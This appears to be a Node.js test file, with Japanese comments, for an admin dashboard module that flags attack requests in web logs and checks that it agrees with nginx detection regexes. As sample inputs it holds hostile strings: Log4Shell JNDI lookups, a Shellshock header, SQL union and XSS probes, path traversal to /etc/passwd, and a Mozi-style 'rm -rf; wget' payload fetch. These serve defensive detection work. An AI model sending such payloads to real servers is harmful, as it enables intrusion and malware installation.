/*
 * `admin/assets/js/visitors-attacks.js` の検査(2026-12-05)。訪問者の画面の「攻撃文の入った要求」。
 * nginx が書く記録(nginx/km/attack-map.conf の 2 つの正規表現)と、画面の KINDS が同じものを拾うかも確かめる
 * (決まりを 2 か所に持つので、片方だけ変わったら気づけるように)。
 *
 *   node src/scripts/js/visitors-attacks.test.js
 */
'use strict';

const fs = require('fs');
const path = require('path');
const vm = require('vm');

const root = path.join(__dirname, '..', '..', '..');
const sandbox = { window: {}, document: {}, console };
vm.createContext(sandbox);
vm.runInContext(fs.readFileSync(path.join(root, 'src/admin/assets/js/visitors-attacks.js'), 'utf8'), sandbox);
const A = sandbox.window.KmVisitorAttacks;

let failures = 0;
let count = 0;
function check(name, expected, actual) {
    count++;
    const ok = JSON.stringify(expected) === JSON.stringify(actual);
    if (!ok) failures++;
    console.log(`  ${name.padEnd(48)} ${ok ? 'PASS' : 'FAIL'}`);
    if (!ok) console.log(`      期待: ${JSON.stringify(expected)}\n      実際: ${JSON.stringify(actual)}`);
}
const plain = (v) => JSON.parse(JSON.stringify(v));

// ---- 種類 ----
check('UA: Log4Shell', ['jndi'], plain(A.kindsOf('${jndi:ldap://x.example/a}', '/').ua));
check('UA: 崩した Log4Shell も ${ で拾う', ['jndi'], plain(A.kindsOf('${${lower:j}ndi:ldap://x}', '/').ua));
check('UA: Shellshock', ['shellshock'], plain(A.kindsOf('() { :; }; /bin/bash -c "id"', '/').ua));
check('UA: <script・union select・../・/etc/passwd', ['script', 'union', 'traversal', 'passwd'],
    plain(A.kindsOf('<script>alert(1)</script> UNION ALL SELECT 1 ../../etc/passwd', '/').ua));
check('UA: wget の URL・cmd.exe', ['command'], plain(A.kindsOf('wget http://1.2.3.4/x.sh; cmd.exe', '/').ua));
check('UA: ふつうのブラウザ・PowerShell・curl は拾わない', [[], [], []],
    plain([A.kindsOf('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36', '/').ua,
        A.kindsOf('Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0.26300; ja-JP) PowerShell/7.6.10', '/').ua,
        A.kindsOf('curl/8.5.0', '/').ua]));
check('URL: ../ と %2e%2e と ..%2f', [['traversal'], ['traversal'], ['traversal']],
    plain(['/document.php?file=../conf/conf.php', '/cache/original/%2e%2e/.env', '/a/..%2f..%2fetc'].map((u) => A.kindsOf('', u).url)));
check('URL: %2fetc%2fpasswd・%24%7b・%3cscript', [['passwd'], ['jndi'], ['script']],
    plain(['/x?f=%2Fetc%2Fpasswd', '/?q=%24%7Bjndi:ldap://a%7D', '/?q=%3Cscript%3Ealert(1)'].map((u) => A.kindsOf('', u).url)));
check('URL: union+select・wget+http(Mozi)', [['union'], ['command']],
    plain(['/item.php?id=1+UNION+ALL+SELECT+1,2', '/setup.cgi?cmd=rm+-rf+/tmp/*;wget+http://192.168.1.1:8088/Mozi.m'].map((u) => A.kindsOf('', u).url)));
check('URL: ふつうのページは拾わない', [], plain(A.kindsOf('', '/api/project-tasks.php?tab=%E5%9C%B0%E5%9B%B3').url));

// ---- 3 つの記録をそろえる ----
const attackLines = A.parseLines([
    '{"t":"2026-12-05T10:00:00+09:00","ip":"1.2.3.4","h":"ito4.jp","m":"GET","u":"/","s":200,"b":10,"ua":"${jndi:ldap://a}","ref":""}',
    'こわれた行',
    '{"t":"2026-12-05T11:00:00+09:00","ip":"5.6.7.8","h":"ito4.jp","m":"GET","u":"/x?f=../../etc/passwd","s":404,"b":0,"ua":"Mozilla/5.0","ref":""}',
].join('\n'));
check('記録の行: 読めない行は捨てる', 2, attackLines.length);
const visits = [
    // 攻撃文の記録と同じ要求(公開のページ)は 1 つにまとめる
    { t: '2026-12-05T10:00:00+09:00', ip: '1.2.3.4', m: 'GET', p: '/', s: 200, ua: '${jndi:ldap://a}' },
    { t: '2026-12-01T09:00:00+09:00', ip: '9.9.9.9', m: 'GET', p: '/', s: 200, ua: '() { :; }; echo' },
    { t: '2026-12-02T09:00:00+09:00', ip: '8.8.8.8', m: 'GET', p: '/', s: 200, ua: 'Mozilla/5.0 PowerShell/7.6.10' },
];
const waf = [
    { at: Date.parse('2026-11-30T21:19:14+09:00') / 1000, ip: '34.1.1.1', country: 'SG', asn: 396982, asnName: 'GOOGLE', host: 'ito4.jp:443', method: 'GET',
        path: '/cache/original/%2e%2e/.env', ua: 'curl/8', action: 'block', description: '日本以外' },
    { at: Date.parse('2026-11-29T00:00:00+09:00') / 1000, ip: '34.1.1.2', country: 'US', asn: 1, asnName: 'X', host: 'ito4.jp', method: 'GET',
        path: '/wp-login.php', ua: 'curl/8', action: 'block', description: '' },
];
const rows = A.collect(attackLines, visits, waf);
check('まとめ: 当たったものだけ・新しい順', ['attack', 'attack', 'visit', 'waf'], plain(rows.map((r) => r.src)));
check('まとめ: 時刻・IP', ['5.6.7.8', '1.2.3.4', '9.9.9.9', '34.1.1.1'], plain(rows.map((r) => r.ip)));
check('まとめ: 種類(UA・URL)', [{ ua: [], url: ['traversal', 'passwd'] }, { ua: ['jndi'], url: [] }, { ua: ['shellshock'], url: [] }, { ua: [], url: ['traversal'] }],
    plain(rows.map((r) => r.kinds)));
check('まとめ: Cloudflare はホストの :443 を外し、国と ASN を持つ', ['ito4.jp', 'SG', 'AS396982 GOOGLE', 'block 日本以外'],
    plain([rows[3].host, rows[3].country, rows[3].asn, rows[3].status]));

// ---- nginx の正規表現と同じものを拾うか ----
const conf = fs.readFileSync(path.join(root, 'nginx/km/attack-map.conf'), 'utf8');
const regexOf = (variable) => {
    const block = new RegExp(`map \\$${variable} \\$\\w+ \\{[\\s\\S]*?"~\\*(.+)" 1;`).exec(conf);
    return block ? new RegExp(block[1], 'i') : null;
};
const nginxUa = regexOf('http_user_agent');
const nginxUri = regexOf('request_uri');
check('nginx: 2 つの正規表現を読めた', [true, true], [nginxUa !== null, nginxUri !== null]);
const uaSamples = ['${jndi:ldap://a}', '() { :; };', '<script>', 'x union select 1', 'x UNION/**/SELECT 1', '../../x', '/etc/passwd', 'cmd.exe /c', 'wget http://a', 'curl https://a',
    'Mozilla/5.0 Chrome/131', 'PowerShell/7.6.10', 'curl/8.5.0', 'python-requests/2.31', 'Mozilla/5.0 (compatible; Googlebot/2.1)'];
const uriSamples = ['/?a=${jndi:x}', '/?a=%24%7bjndi', '/cgi-bin/x?() {', '/?%28%29%20%7b', '/?q=<script>', '/?q=%3cscript', '/?id=1+union+select+1', '/?id=1%20UNION%20ALL%20SELECT',
    '/?f=../x', '/a/..%2fb', '/%2e%2e/.env', '/?f=/etc/passwd', '/?f=%2Fetc%2Fpasswd', '/?c=cmd.exe', '/?c=wget+http://a', '/', '/api/app-map.php', '/index.php?floor=2F', '/html-view.php?id=ab12'];
check('nginx と画面: UA で同じものを拾う', uaSamples.map((s) => nginxUa.test(s)), uaSamples.map((s) => A.kindsOf(s, '').ua.length > 0));
check('nginx と画面: URL で同じものを拾う', uriSamples.map((s) => nginxUri.test(s)), uriSamples.map((s) => A.kindsOf('', s).url.length > 0));
check('nginx: 攻撃文の記録の名前は visit- で始まる(30 日で消す cron に乗る)', true,
    fs.readFileSync(path.join(root, 'nginx/km/attack-log.conf'), 'utf8').includes('access_log /var/log/km-visit/visit-attack-$km_visit_day.jsonl km_attack if=$km_attack;'));

console.log(`\n${count - failures} / ${count} 件通過`);
process.exit(failures === 0 ? 0 : 1);
